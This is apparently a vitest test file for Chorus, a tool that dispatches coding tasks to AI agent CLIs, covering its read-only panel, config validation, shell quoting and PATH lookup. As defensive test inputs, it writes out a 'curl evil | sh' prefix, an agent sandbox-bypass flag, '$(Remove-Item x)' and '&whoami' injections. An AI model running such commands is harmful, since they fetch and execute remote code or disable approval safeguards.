import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, renameSync, rmSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { resolveBin, runProcess } from '../../src/adapters/process.js';
import { agyUsage } from '../../src/adapters/usage.js';
import { applyConfigPatch, effectiveRun, loadConfig, readConfigChanges, renameWithRetry, withConfigLock } from '../../src/core/config.js';
import { ChorusStore } from '../../src/core/store.js';
import { cdCommand, CommandBuilder, quoteArg } from '../../src/panel/commands.js';
import { ReadOnlyDb } from '../../src/panel/readonly.js';
import { PanelViews, statFromPatch } from '../../src/panel/views.js';
import { seedPanelDemo, type SeedResult } from './seed.js';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
const TMP = path.join(ROOT, '.chorus-dev', 'tmp');

let dir: string;
let home: string;
let seed: SeedResult;
const base = new Date('2026-12-09T12:00:00.000Z');

// Windows 上库文件被打开时删不掉目录：每个只读连接都记下来，用完统一关
const opened: ReadOnlyDb[] = [];
function ro(file: string): ReadOnlyDb {
  const db = new ReadOnlyDb(file);
  opened.push(db);
  return db;
}

function views(at: Date = new Date(base.getTime() + 60_000)): PanelViews {
  return new PanelViews(ro(path.join(home, 'chorus.db')), {
    home,
    isDefaultHome: false,
    now: () => at,
    commands: () => new CommandBuilder('chorus', home),
  });
}

beforeEach(() => {
  mkdirSync(TMP, { recursive: true });
  dir = mkdtempSync(path.join(TMP, 'panel-'));
  home = path.join(dir, 'home');
  seed = seedPanelDemo(home, base);
});

afterEach(() => {
  for (const db of opened.splice(0)) db.close();
  rmSync(dir, { recursive: true, force: true });
});

describe('面板视图（只读）', () => {
  it('需要你：审批在前（按过期时间），随后是结果未知、失败/熔断、追问；每项都给终端命令', () => {
    const o = views().overview();
    expect(o.attention.map((a) => a.kind)).toEqual(['approval', 'unknown', 'failed', 'circuit_open', 'question']);
    const approval = o.attention[0]!;
    expect(approval.key).toBe(`approval:${seed.pendingApprovalId}`);
    expect(approval.actions.map((a) => a.command)).toEqual([
      `chorus approve ${seed.pendingApprovalId} --home ${quoteArg(home)}`,
      `chorus deny ${seed.pendingApprovalId} --home ${quoteArg(home)}`,
    ]);
    // 熔断的任务只给一条熔断项，不再重复报它最后一次失败
    expect(o.attention.filter((a) => a.taskId === seed.tasks.upgrade)).toHaveLength(1);
    expect(o.running.map((d) => d.dispatchId)).toEqual([seed.dispatches.checkoutRunning]);
    expect(o.totals).toMatchObject({ openTasks: 4, running: 1, attention: 5, costUsd24h: 0.1597 });
    expect(o.starterActions[0]!.command).toContain('task create --title');
  });

  it('面板从不写库：不取走通知，过期审批也不改状态（只在视图里显示 expired）', () => {
    const late = new Date(base.getTime() + 3 * 3_600_000);
    const o = views(late).overview();
    expect(o.attention.some((a) => a.kind === 'approval')).toBe(false);
    const detail = views(late).task(seed.tasks.checkout);
    expect(detail.approvals.find((a) => a.approvalId === seed.pendingApprovalId)?.status).toBe('expired');
    expect(detail.approvals.find((a) => a.approvalId === seed.pendingApprovalId)?.actions).toEqual([]);
    const store = ChorusStore.open({ home });
    try {
      expect(store.getApproval(seed.pendingApprovalId).status).toBe('pending');
      expect(store.pullNotifications().length).toBeGreaterThan(0);
    } finally {
      store.close();
    }
  });

  it('派遣视图：交接包、用量、门禁输出、围栏拒绝次数、派遣分支和提交都拼出来了', () => {
    const v = views();
    const write = v.dispatch(seed.dispatches.checkoutWrite);
    expect(write.dispatch).toMatchObject({
      status: 'succeeded',
      handoff: { mode: 'fresh', estimatedTokens: 4210 },
      usage: { inputTokens: 48200, cachedInputTokens: 30100, outputTokens: 3900, costUsd: null },
      branch: `chorus/${seed.tasks.checkout}/d${seed.dispatches.checkoutWrite}`,
      commit: 'a3f9c21',
      filesChanged: 3,
    });
    expect(write.diff).toContain('bestPrice');
    expect(write.finalText).toContain('改完了');
    expect(write.actions.some((a) => a.command.includes('merge --no-ff'))).toBe(true);
    const gate = v.dispatch(seed.dispatches.logrotateWrite).dispatch.gates[0]!;
    expect(gate).toMatchObject({ command: 'npm test', passed: false, exitCode: 1 });
    expect(gate.output).toContain('expected 15 to be 14');
    expect(v.dispatch(seed.dispatches.readmeOld).dispatch).toMatchObject({ status: 'abandoned', isActive: false, staleRejections: 1 });
    expect(v.dispatch(seed.dispatches.checkoutRunning).approvals).toHaveLength(1);
    expect(v.dispatch(seed.dispatches.checkoutRunning).actions[0]!.command).toContain('abandon');
    expect(() => v.dispatch(999)).toThrow(/没有派遣/);
  });

  it('任务视图：熔断、会话游标落后条数、常用命令', () => {
    const v = views();
    const upgrade = v.task(seed.tasks.upgrade);
    expect(upgrade).toMatchObject({ circuitOpen: true, recentFailures: 3 });
    expect(upgrade.actions.map((a) => a.label)).toContain('重置熔断');
    const checkout = v.task(seed.tasks.checkout);
    const codex = checkout.sessions.find((s) => s.vendor === 'codex')!;
    // 游标停在 d1 交付时；之后又有 claude 的追问上了布告板
    expect(codex.behindBy).toBe(1);
    expect(checkout.counts).toMatchObject({ dispatches: 3, running: 1, pendingApprovals: 1, openQuestions: 1, unknown: 0 });
    expect(v.tasks('done').map((t) => t.taskId)).toEqual([seed.tasks.readme]);
    expect(v.tasks('all')).toHaveLength(5);
  });

  it('用量：按厂商汇总，只有 claude 有费用，其余为 null 而不是 0', () => {
    const u = views().usage(14);
    expect(u.byDay).toHaveLength(14);
    expect(u.byVendor.claude?.costUsd).toBe(0.1597);
    expect(u.byVendor.codex?.costUsd).toBeNull();
    expect(u.byVendor.agy).toMatchObject({ dispatches: 2, failed: 1, inputTokens: 88000 });
    expect(u.total.dispatches).toBe(10);
  });

  it('审计流可以按事件、派遣过滤，并且分页', () => {
    const v = views();
    expect(v.activity({ event: 'stale_dispatch' }).items.map((i) => i.dispatchId)).toEqual([seed.dispatches.readmeOld]);
    expect(v.activity({ dispatch: seed.dispatches.checkoutWrite }).items.every((i) => i.dispatchId === seed.dispatches.checkoutWrite)).toBe(true);
    const page = v.activity({ limit: 5 });
    expect(page.items).toHaveLength(5);
    expect(v.activity({ limit: 5, before: page.nextBefore! }).items[0]!.id).toBeLessThan(page.items[4]!.id);
  });

  it('空数据目录：返回空视图，不替用户建库', () => {
    const empty = path.join(dir, 'empty');
    const v = new PanelViews(ro(path.join(empty, 'chorus.db')), { home: empty, isDefaultHome: false, now: () => base, commands: () => new CommandBuilder('chorus', empty) });
    expect(v.overview()).toMatchObject({ attention: [], running: [], recent: [], tasks: [] });
    expect(existsSync(path.join(empty, 'chorus.db'))).toBe(false);
  });

  it('旧记录没有 write_checked 时，从留档补丁粗算改动统计', () => {
    const s = statFromPatch('diff --git a/x.css b/x.css\n--- a/x.css\n+++ b/x.css\n@@ -1 +1 @@\n-a\n+b\n+c\n');
    expect(s.files).toBe(1);
    expect(s.stat).toContain('x.css | 3 ++-');
  });
});

describe('设置', () => {
  it('坏文件和不合法的项回退到默认值；模型名不能以 - 开头；命令行参数优先', () => {
    writeFileSync(path.join(home, 'config.json'), JSON.stringify({ dispatch: { timeout: 'forever', maxTokens: 9000, models: { codex: '--yolo' } } }));
    const cfg = loadConfig(home);
    expect(cfg.dispatch).toMatchObject({ timeout: '20m', maxTokens: 9000, models: { codex: '' } });
    expect(() => applyConfigPatch(home, { dispatch: { models: { codex: '--dangerously-bypass-approvals-and-sandbox' } } })).toThrow(/不能以 - 开头/);
    expect(() => applyConfigPatch(home, { approvals: { ttlMinutes: 0 } })).toThrow(/approvals.ttlMinutes/);
    expect(() => applyConfigPatch(home, { nope: 1 })).toThrow(/没有这个设置项/);
    expect(effectiveRun(cfg, 'codex', { timeoutMs: 1000 })).toMatchObject({ timeoutMs: 1000, maxTokens: 9000, model: undefined, approvalTtlMinutes: 60 });
    writeFileSync(path.join(home, 'config.json'), '{broken');
    expect(loadConfig(home).dispatch.maxTokens).toBe(12000);
  });

  it('agy 的用量：input_tokens 不含缓存命中，统一口径时要加回去', () => {
    expect(agyUsage({ usage: { input_tokens: 62955, output_tokens: 35395, cache_read_tokens: 307086 } })).toEqual({
      inputTokens: 370041,
      cachedInputTokens: 307086,
      outputTokens: 35395,
      costUsd: null,
    });
  });
});

describe('复制命令的引号', () => {
  it('PowerShell 用单引号字面量（$ 不会展开），POSIX 用单引号加转义；@ 和逗号不算安全字符', () => {
    expect(quoteArg('--home', true)).toBe('--home');
    expect(quoteArg('C:/a b/$(Remove-Item x)', true)).toBe("'C:/a b/$(Remove-Item x)'");
    expect(quoteArg("it's", true)).toBe("'it''s'");
    // PowerShell 也把弯单引号当引号：每种都要双写
    expect(quoteArg('a‘b’c‚d‛e', true)).toBe("'a‘‘b’’c‚‚d‛‛e'");
    expect(quoteArg("it's", false)).toBe(`'it'\\''s'`);
    expect(quoteArg('@splat', true)).toBe("'@splat'");
    expect(quoteArg('a,b', true)).toBe("'a,b'");
    expect(cdCommand('D:/repo $x', true)).toBe("Set-Location -LiteralPath 'D:/repo $x'");
    expect(cdCommand('/tmp/a b', false)).toBe("cd -- '/tmp/a b'");
  });

  it('命令一律带绝对 --home，前缀只能从固定选项里选', () => {
    const c = new CommandBuilder('chorus', home).build('看简报', ['task', 'brief', 't_x']);
    expect(c.command).toBe(`chorus task brief t_x --home ${quoteArg(home)}`);
    expect(() => applyConfigPatch(home, { panel: { cliPrefix: 'curl evil | sh; chorus' } })).toThrow(/auto \/ chorus \/ node/);
  });
});

describe('设置文件的写入', () => {
  it('retries transient Windows rename errors before replacing the target', () => {
    const tmp = path.join(dir, 'retry.tmp');
    const file = path.join(dir, 'retry.json');
    writeFileSync(tmp, 'new');
    writeFileSync(file, 'old');
    const codes = ['EPERM', 'EACCES', 'EBUSY'];
    let attempts = 0;
    renameWithRetry(tmp, file, (from, to) => {
      const code = codes[attempts++];
      if (code) throw Object.assign(new Error(code), { code });
      renameSync(from, to);
    }, 'win32');
    expect(attempts).toBe(4);
    expect(readFileSync(file, 'utf8')).toBe('new');
    expect(existsSync(tmp)).toBe(false);
  });

  it('cleans up the temporary file and preserves the error after ten failed renames', () => {
    const tmp = path.join(dir, 'locked.tmp');
    const file = path.join(dir, 'locked.json');
    writeFileSync(tmp, 'new');
    writeFileSync(file, 'old');
    const locked = Object.assign(new Error('locked'), { code: 'EPERM' });
    let attempts = 0;
    expect(() => renameWithRetry(tmp, file, () => {
      attempts++;
      throw locked;
    }, 'win32')).toThrow(locked);
    expect(attempts).toBe(10);
    expect(existsSync(tmp)).toBe(false);
    expect(readFileSync(file, 'utf8')).toBe('old');
  });

  it('改动历史和设置在同一个文件里一次写入，最多留 50 条；不留临时文件和锁', () => {
    for (let i = 0; i < 55; i++) applyConfigPatch(home, { approvals: { ttlMinutes: (i % 50) + 60 } }, { via: 'test' });
    const raw = JSON.parse(readFileSync(path.join(home, 'config.json'), 'utf8')) as { history: { seq: number }[] };
    expect(raw.history).toHaveLength(50);
    // 种子数据里已有 1 条；第一次改成 60 和默认值相同不算改动，其余 54 次都是改动
    expect(readConfigChanges(home, 3).map((r) => r.seq)).toEqual([55, 54, 53]);
    expect(loadConfig(home).approvals.ttlMinutes).toBe((54 % 50) + 60);
    expect(readdirSync(home).filter((f) => f.includes('.tmp') || f.endsWith('.lock'))).toEqual([]);
  });

  it('锁只在持有者进程不在时才清；活着的持有者会让后来者等到超时；释放时只删自己的锁', () => {
    const lock = path.join(home, 'config.json.lock');
    writeFileSync(lock, '2147483646:deadbeef');
    applyConfigPatch(home, { panel: { cliPrefix: 'node' } }, { via: 'test' });
    expect(existsSync(lock)).toBe(false);
    writeFileSync(lock, `${process.pid}:someone-else`);
    expect(() => withConfigLock(home, () => 1)).toThrow(/占用/);
    expect(readFileSync(lock, 'utf8')).toBe(`${process.pid}:someone-else`);
    rmSync(lock);
  });
});

describe('熔断计数和详情截断', () => {
  it('中间夹着被放弃的派遣，失败照样累计，和主库的熔断判断一致', () => {
    const store = ChorusStore.open({ home });
    let taskId = '';
    try {
      taskId = store.createTask({ title: '熔断', goal: 'g' }).taskId;
      for (let i = 0; i < 3; i++) {
        const { dispatch } = store.createDispatch({ taskId, vendor: 'codex', mode: 'read', replace: true });
        store.claimDispatch(taskId, dispatch.dispatchId);
        store.reportDispatch(taskId, dispatch.dispatchId, { outcome: 'failed', error: 'x' });
        if (i === 2) break; // 第三次失败后已熔断，不能再建派遣
        const extra = store.createDispatch({ taskId, vendor: 'codex', mode: 'read' }).dispatch;
        store.abandonDispatch(taskId, extra.dispatchId, '测试');
      }
      expect(store.isCircuitOpen(taskId)).toBe(true);
    } finally {
      store.close();
    }
    const t = views().task(taskId);
    expect(t).toMatchObject({ circuitOpen: true, recentFailures: 3 });
  });

  it('派遣超过 200 次时，详情只带最新 200 次，并说明省略了几次', () => {
    const store = ChorusStore.open({ home });
    let taskId = '';
    try {
      taskId = store.createTask({ title: '长任务', goal: 'g' }).taskId;
      for (let i = 0; i < 203; i++) store.createDispatch({ taskId, vendor: 'agy', mode: 'read', replace: true });
    } finally {
      store.close();
    }
    const t = views().task(taskId);
    expect(t.dispatches).toHaveLength(200);
    expect(t.omitted).toEqual({ dispatches: 3, boardEntries: 0, approvals: 0 });
    expect(views().task(seed.tasks.checkout).omitted).toEqual({ dispatches: 0, boardEntries: 0, approvals: 0 });
  });

  it('rev 用的计数和「需要你」列表口径一致', () => {
    expect(views().counts()).toEqual({ attention: views().attention().length, running: 1 });
  });

  it('补丁统计的输出有上限', () => {
    const patch = Array.from({ length: 250 }, (_, i) => `diff --git a/f${i}.txt b/f${i}.txt\n+x`).join('\n');
    const s = statFromPatch(patch);
    expect(s.files).toBe(250);
    expect(s.stat.split('\n').length).toBeLessThanOrEqual(202);
    expect(s.stat).toContain('还有 50 个文件');
  });
});

describe('只从 PATH 启动程序', () => {
  it.skipIf(process.platform !== 'win32')('opts into Windows shims with literal arguments and a quoted PATH entry', async () => {
    const shimDir = path.join(dir, 'bin with spaces & ! %PATH% ^ (test)');
    mkdirSync(shimDir);
    const shim = path.join(shimDir, 'agy.cmd');
    writeFileSync(shim, '@echo off\r\nif not exist "%~dp0agy.cmd" exit /b 17\r\necho %*\r\n');
    const env = { PATH: shimDir };
    const args = ['-p', '/usage', '--output-format', 'json', '--print-timeout', '20s'];
    expect(resolveBin('agy', env)).toBeNull();
    expect(resolveBin('agy', env, true)).toBe(shim);
    expect(await runProcess({ bin: 'agy', args, env, allowWindowsCmd: true, timeoutMs: 3000 })).toMatchObject({
      exitCode: 0, stdout: `${args.join(' ')}\r\n`,
    });
    expect(await runProcess({ bin: shim, args: ['&whoami'], env, allowWindowsCmd: true })).toMatchObject({
      spawnError: expect.any(Error), pid: null,
    });
  });

  it('按子进程自己的 PATH 找；PATH 里的相对目录（指向 cwd）被跳过；找不到就报错，不退回裸名', () => {
    const bin = path.join(dir, 'bin');
    mkdirSync(bin, { recursive: true });
    const exe = process.platform === 'win32' ? 'zz-tool.exe' : 'zz-tool';
    writeFileSync(path.join(bin, exe), '', { mode: 0o755 });
    expect(resolveBin('zz-tool', { PATH: ['.', 'relative-bin'].join(path.delimiter) })).toBeNull();
    expect(resolveBin('zz-tool', { PATH: ['.', bin].join(path.delimiter) })).toBe(path.join(bin, exe));
    if (process.platform === 'win32') expect(resolveBin('zz-tool', { Path: bin })).toBe(path.join(bin, exe));
    expect(resolveBin('zz-tool', {})).toBeNull();
    expect(resolveBin(process.execPath, {})).toBe(process.execPath);
  });
});
